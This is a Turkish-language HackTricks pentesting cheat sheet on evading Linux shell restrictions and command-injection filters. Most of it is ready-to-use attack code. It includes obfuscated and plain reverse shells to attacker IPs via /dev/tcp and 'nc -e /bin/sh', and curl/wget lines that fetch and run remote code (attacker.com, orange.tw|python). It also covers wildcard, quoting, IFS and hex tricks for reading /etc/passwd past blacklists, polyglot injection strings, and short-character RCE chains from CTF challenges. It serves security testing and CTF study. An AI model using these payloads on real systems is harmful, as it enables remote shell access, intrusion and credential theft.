# Linux Kısıtlamalarını Aşma

{{#include ../../../banners/hacktricks-training.md}}

## Yaygın Kısıtlamaları Aşma Yöntemleri

PayloadsAllTheThings, Bo0oM'un cheat sheet'i ve bağlantısı verilen iki Secjuice makalesindeki command-injection ve WAF-evasion koleksiyonları, bu bölümdeki shell sözdizimi farklılıkları hakkında arka plan bilgisi sağlar.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)</sup>

Bir shell sink'i belirlemek ve blind execution'ı doğrulamak için [Command Injection](../../../pentesting-web/command-injection.md) sayfasına bakın.

### Reverse Shell

```bash
# Double-Base64 payload
echo "echo $(echo 'bash -i >& /dev/tcp/10.10.14.8/4444 0>&1' | base64 | base64)|ba''se''6''4 -''d|ba''se''64 -''d|b''a''s''h" | sed 's/ /${IFS}/g'
# echo${IFS}WW1GemFDQXRhU0ErSmlBdlpHVjJMM1JqY0M4eE1DNHhNQzR4TkM0NEx6UTBORFFnTUQ0bU1Rbz0K|ba''se''6''4${IFS}-''d|ba''se''64${IFS}-''d|b''a''s''h
```

### Short Rev shell

```bash
#Trick from Dikline
#Get a rev shell with
(sh)0>/dev/tcp/10.10.10.10/443
#Then get the out of the rev shell executing inside of it:
exec >&0
```

### Bypass yolları ve yasaklı kelimeler

```bash
# Question mark binary substitution
/usr/bin/p?ng # /usr/bin/ping
nma? -p 80 localhost # /usr/bin/nmap -p 80 localhost

# Wildcard(*) binary substitution
/usr/bin/who*mi # /usr/bin/whoami

# Wildcard + local directory arguments
touch -- -la # -- stops processing options after the --
ls *
echo * #List current files and folders with echo and wildcard

# [chars]
/usr/bin/n[c] # /usr/bin/nc

# Quotes
'p'i'n'g # ping
"w"h"o"a"m"i # whoami
ech''o test # echo test
ech""o test # echo test
bas''e64 # base64

#Backslashes
\u\n\a\m\e \-\a # uname -a
/\b\i\n/////s\h

# $@
who$@ami #whoami

# Transformations (case, reverse, base64)
$(tr "[A-Z]" "[a-z]"<<<"WhOaMi") #whoami -> Upper case to lower case
$(a="WhOaMi";printf %s "${a,,}") #whoami -> transformation (only bash)
$(rev<<<'imaohw') #whoami
bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==) #base64

# Execution through $0
echo whoami|$0

# Uninitialized variables: A uninitialized variable equals to null (nothing)
cat$u /etc$u/passwd$u # Use the uninitialized variable without {} before any symbol
p${u}i${u}n${u}g # Equals to ping, use {} to put the uninitialized variables between valid characters

# New lines
p\
i\
n\
g # These 4 lines will equal to ping

# Fake commands
p$(u)i$(u)n$(u)g # Equals to ping but 3 errors trying to execute "u" are shown
w`u`h`u`o`u`a`u`m`u`i # Equals to whoami but 5 errors trying to execute "u" are shown

# Concatenation of strings using history
!-1 # This will be substitute by the last command executed, and !-2 by the penultimate command
mi # This will throw an error
whoa # This will throw an error
!-1!-2 # This will execute whoami
```

### Yasaklanmış boşlukları atlatma

```bash
# {form}
{cat,lol.txt} # cat lol.txt
{echo,test} # echo test

# IFS - Internal field separator, change " " for any other character ("]" in this case)
cat${IFS}/etc/passwd # cat /etc/passwd
cat$IFS/etc/passwd # cat /etc/passwd

# Put the command line in a variable and then execute it
IFS=];b=wget]10.10.14.21:53/lol]-P]/tmp;$b
IFS=];b=cat]/etc/passwd;$b # Using 2 ";"
IFS=,;`cat<<<cat,/etc/passwd` # Using cat twice
#  Other way, just change each space for ${IFS}
echo${IFS}test

# Using hex format
X=$'cat\x20/etc/passwd'&&$X

# Using tabs
echo "ls\x09-l" | bash

# Undefined variables and !
$u $u # This will be saved in the history and can be used as a space, please notice that the $u variable is undefined
uname!-1\-a # This equals to uname -a
```

### Backslash ve slash bypass'ı

```bash
cat ${HOME:0:1}etc${HOME:0:1}passwd
cat $(echo . | tr '!-0' '"-1')etc$(echo . | tr '!-0' '"-1')passwd
```

### Pipe'ları bypass etme

```bash
bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==)
```

### Hex encoding ile bypass

```bash
echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"
cat `echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"`
abc=$'\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64';cat "$abc"
`echo $'cat\x20\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64'`
cat `xxd -r -p <<< 2f6574632f706173737764`
xxd -r -ps <(echo 2f6574632f706173737764)
cat `xxd -r -ps <(echo 2f6574632f706173737764)`
```

### Sekizlik kaçışlarla harf içermeyen komut adları

Bash'in ANSI-C `$'...'` alıntılaması, komut sözcüğü oluşturulurken sekizlik kaçışları çözümler.<sup>[[7]](#references)</sup>

Bu nedenle, `$`, tek tırnak, ters eğik çizgi, rakamlar ve komut ayırıcısına hâlâ izin veriyorsa harf engelleme listesi etkisiz kalabilir. Bu yöntem, doğru şekilde alıntılanmış bir veri argümanı olarak iletilen girdiyi atlatmaz.<sup>[[13]](#references)</sup>

Bu yerel testte, `:` önceki komutu temsil eder ve `\151\144`, `id` olarak çözülür.<sup>[[7]](#references)</sup> Sözcük ayırıcı kullanılabiliyorsa argümanlar ayrı sözcükler olarak kodlanabilir.<sup>[[13]](#references)</sup>

```bash
:;$'\151\144'
```

### IP'leri Bypass Etme

```bash
# Decimal IPs
127.0.0.1 == 2130706433
```

### Zaman tabanlı veri sızdırma

```bash
time if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi
```

### Ortam Değişkenlerinden Karakter Alma

```bash
echo ${LS_COLORS:10:1} #;
echo ${PATH:0:1} #/
```

### DNS data sızdırma

Out-of-band callback'ler için Burp Collaborator gibi collaborator tarzı bir hizmet, hedef uygulamanın harici bir sunucuyla etkileşime geçmesini sağlayabilir; mevcut [**pingb**](http://pingb.in) bağlantısı güncel erişilebilirlik iddiası olarak değil, geçmişten kalan bir yönlendirme olarak korunmuştur.<sup>[[6]](#references)</sup>

### Builtin komutlar

Kısıtlı bir shell'de kullanılabilir builtin komutlar, bu örneklerde kullanılabilecek geriye kalan komut yüzeyidir; Bash, builtin komutlarını ve yürütme dilbilgisini belgeler.<sup>[[7]](#references)</sup> Fikir [**devploit**](https://twitter.com/devploit)'ten.\
Mevcut [**shell builtins**](https://www.gnu.org/software/bash/manual/html_node/Shell-Builtin-Commands.html) yönlendirmesiyle başlayın, ardından Bash'e özgü şu teknikleri deneyin:<sup>[[7]](#references)</sup>

```bash
# Get list of builtins
declare builtins

# In these cases PATH won't be set, so you can try to set it
PATH="/bin" /bin/ls
export PATH="/bin"
declare PATH="/bin"
SHELL=/bin/bash

# Hex
$(echo -e "\x2f\x62\x69\x6e\x2f\x6c\x73")
$(echo -e "\x2f\x62\x69\x6e\x2f\x6c\x73")

# Input
read aaa; exec $aaa #Read more commands to execute and execute them
read aaa; eval $aaa

# Get "/" char using printf and env vars
printf %.1s "$PWD"
## Execute /bin/ls
$(printf %.1s "$PWD")bin$(printf %.1s "$PWD")ls
## To get several letters you can use a combination of printf and
declare
declare functions
declare historywords

# Read flag in current dir
source f*
flag.txt:1: command not found: CTF{asdasdasd}

# Read file with read
while read -r line; do echo $line; done < /etc/passwd

# Get env variables
declare

# Get history
history
declare history
declare historywords

# Disable special builtins chars so you can abuse them as scripts
[ #[: ']' expected
## Disable "[" as builtin and enable it as script
enable -n [
echo -e '#!/bin/bash\necho "hello!"' > /tmp/[
chmod +x [
export PATH=/tmp:$PATH
if [ "a" ]; then echo 1; fi # Will print hello!
```

### Polyglot command injection

```bash
1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS}
/*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/
```

### Potansiyel regex'leri bypass etme

```bash
# A regex that only allow letters and numbers might be vulnerable to new line characters
1%0a`curl http://attacker.com`
```

### Bashfuscator

Aşağıdaki çağrı, açık kaynaklı bir Bash obfuscation framework’ü olan Bashfuscator’ı kullanır; kod yorumundaki repository bağlantısı gezinme amacıyla korunmuştur.<sup>[[8]](#references)</sup>

```bash
# From https://github.com/Bashfuscator/Bashfuscator
./bashfuscator -c 'cat /etc/passwd'
```

### 5 karakterle RCE

Aşağıdaki iki tarihî 5 karakterlik örnek, meydan okuma yeniden üretimleri olarak korunmuştur: birincil meydan okuma deposuna [Orange Tsai’nin deposundan](https://github.com/orangetw/My-CTF-Web-Challenges) ulaşılabilir; kod bloğundaki ikinci write-up bağlantısı ise mevcut erişilebilirliği doğrulanmamış bir gezinme bağlantısıdır.<sup>[[9]](#references)</sup>

```bash
# From the Orange Tsai BabyFirst Revenge challenge: https://github.com/orangetw/My-CTF-Web-Challenges#babyfirst-revenge
#Orange Tsai solution
## Step 1: generate `ls -t>g` to file "_" to be able to execute ls ordening names by cration date
http://host/?cmd=>ls\
http://host/?cmd=ls>_
http://host/?cmd=>\ \
http://host/?cmd=>-t\
http://host/?cmd=>\>g
http://host/?cmd=ls>>_

## Step2: generate `curl orange.tw|python` to file "g"
## by creating the necesary filenames and writting that content to file "g" executing the previous generated file
http://host/?cmd=>on
http://host/?cmd=>th\
http://host/?cmd=>py\
http://host/?cmd=>\|\
http://host/?cmd=>tw\
http://host/?cmd=>e.\
http://host/?cmd=>ng\
http://host/?cmd=>ra\
http://host/?cmd=>o\
http://host/?cmd=>\ \
http://host/?cmd=>rl\
http://host/?cmd=>cu\
http://host/?cmd=sh _
# Note that a "\" char is added at the end of each filename because "ls" will add a new line between filenames whenwritting to the file

## Finally execute the file "g"
http://host/?cmd=sh g


# Another solution from https://infosec.rm-it.de/2017/11/06/hitcon-2017-ctf-babyfirst-revenge/
# Instead of writing scripts to a file, create an alphabetically ordered the command and execute it with "*"
https://infosec.rm-it.de/2017/11/06/hitcon-2017-ctf-babyfirst-revenge/
## Execute tar command over a folder
http://52.199.204.34/?cmd=>tar
http://52.199.204.34/?cmd=>zcf
http://52.199.204.34/?cmd=>zzz
http://52.199.204.34/?cmd=*%20/h*

# Another curiosity if you can read files of the current folder
ln /f*
## If there is a file /flag.txt that will create a hard link
## to it in the current folder
```

### 4 karakterle RCE

```bash
# In a similar fashion to the previous bypass this one just need 4 chars to execute commands
# it will follow the same principle of creating the command `ls -t>g` in a file
# and then generate the full command in filenames
# generate "g> ht- sl" to file "v"
'>dir'
'>sl'
'>g\>'
'>ht-'
'*>v'

# reverse file "v" to file "x", content "ls -th >g"
'>rev'
'*v>x'

# generate "curl orange.tw|python;"
'>\;\\'
'>on\\'
'>th\\'
'>py\\'
'>\|\\'
'>tw\\'
'>e.\\'
'>ng\\'
'>ra\\'
'>o\\'
'>\ \\'
'>rl\\'
'>cu\\'

# got shell
'sh x'
'sh g'
```

## Read-Only/Noexec/Distroless Bypass

**read-only ve noexec korumalarına** sahip bir dosya sistemindeyseniz veya **distroless bir image** içindeyseniz, ortam Linux `mount(8)` ve Distroless projesinin belgelediği yürütme kısıtlamaları uygular; bağlantı verilen sayfada bu kısıtlamalarla çalışmaya yönelik teknikler yer alır.<sup>[[11]](#references)[[12]](#references)</sup>

{{#ref}}
bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

## Chroot & diğer Jail Bypass'ları

{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

## Space-Based Bash NOP Sled ("Bashsledding")

Bir güvenlik açığı, sonunda `system()` veya başka bir shell'e ulaşan bir argümanı kısmen kontrol etmenize olanak tanıyorsa payload'ın konumu belirsiz olabilir. Alan Cao ve Will Tan, shell payload'ının memory-mapped NVRAM'e püskürtüldüğü ve önüne boşluklar eklendiği, kısıtlı bir gömülü cihaz senaryosunu anlatıyor.<sup>[[5]](#references)</sup>

Bu nedenle, gerçek komutunuzun önüne uzun bir boşluk veya tab karakteri dizisi ekleyerek *Bash için bir NOP sled* oluşturabilirsiniz; Bash, basit bir komutta sözcükleri ayıran boşluklar olarak boşluk ve tab karakterlerini tanımlar.<sup>[[5]](#references)[[7]](#references)</sup>

```bash
# Payload sprayed into an environment variable / NVRAM entry
"                nc -e /bin/sh 10.0.0.1 4444"
# 16× spaces ───┘ ↑ real command
```

Bir ROP chain (veya başka bir memory-corruption primitive), space block içindeki herhangi bir noktadan başlayan bir command-string pointer geçirirse Bash, komuta ulaşana kadar baştaki boşlukları ayrıştırabilir; atıfta bulunulan router exploit'inde bu, belirsiz string offset'lerinin kullanılmasını sağladı.<sup>[[5]](#references)[[7]](#references)</sup>

Kısıtlı gömülü hedeflerdeki pratik kullanım alanları şunlardır:<sup>[[5]](#references)</sup>

1. **Memory-mapped configuration blob'ları** (ör. NVRAM); bunlara süreçler arası erişilebilir.<sup>[[5]](#references)</sup>
2. Saldırganın payload'u hizalamak için NULL byte yazamadığı payload kanalları (alignment probleminin genel bir uyarlaması).<sup>[[5]](#references)</sup>
3. Kaynak kısıtlı sistemlerde BusyBox'ın applet'ler olarak belgelediği, küçük bir BusyBox `ash`/`sh` ortamına sahip gömülü cihazlar.<sup>[[10]](#references)</sup>

> 🛠️  Bu tekniği, kontrollü bir lab ortamında `system()` çağıran ROP gadget'larıyla birleştirin; atıfta bulunulan router araştırması, bu kombinasyonun kısıtlı donanımdaki kullanımını gösteriyor.<sup>[[5]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [PayloadsAllTheThings - Command Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection#exploits)
- [2] [Bo0oM - WAF-bypass-Cheat-Sheet](https://github.com/Bo0oM/WAF-bypass-Cheat-Sheet)
- [3] [Web Application Firewall (WAF) Kaçınma Teknikleri #2 - theMiddle](https://medium.com/secjuice/web-application-firewall-waf-evasion-techniques-2-125995f3e7b0)
- [4] [Web Application Firewall (WAF) Kaçınma Teknikleri #3 - theMiddle](https://www.secjuice.com/web-application-firewall-waf-evasion/)
- [5] [Alan Cao ve Will Tan — Terk edilmiş donanımlarda zero-day açıklarını istismar etme – Trail of Bits blogu](https://blog.trailofbits.com/2025/07/25/exploiting-zero-days-in-abandoned-hardware/)
- [6] [Burp Collaborator - PortSwigger](https://portswigger.net/burp/documentation/desktop/tools/collaborator)
- [7] [bash(1) — Linux kılavuz sayfası](https://man7.org/linux/man-pages/man1/bash.1.html)
- [8] [Bashfuscator](https://github.com/Bashfuscator/Bashfuscator)
- [9] [My-CTF-Web-Challenges — Orange Tsai](https://github.com/orangetw/My-CTF-Web-Challenges)
- [10] [BusyBox](https://busybox.net/downloads/BusyBox.html)
- [11] [mount(8) — Linux kılavuz sayfası](https://man7.org/linux/man-pages/man8/mount.8.html)
- [12] [Distroless](https://github.com/GoogleContainerTools/distroless)
- [13] [Dojo CTF #36: Shell Escape çözüm yazısı — YesWeHack](https://www.yeswehack.com/dojo/dojo-ctf-challenge-winners-36)
{{#include ../../../banners/hacktricks-training.md}}
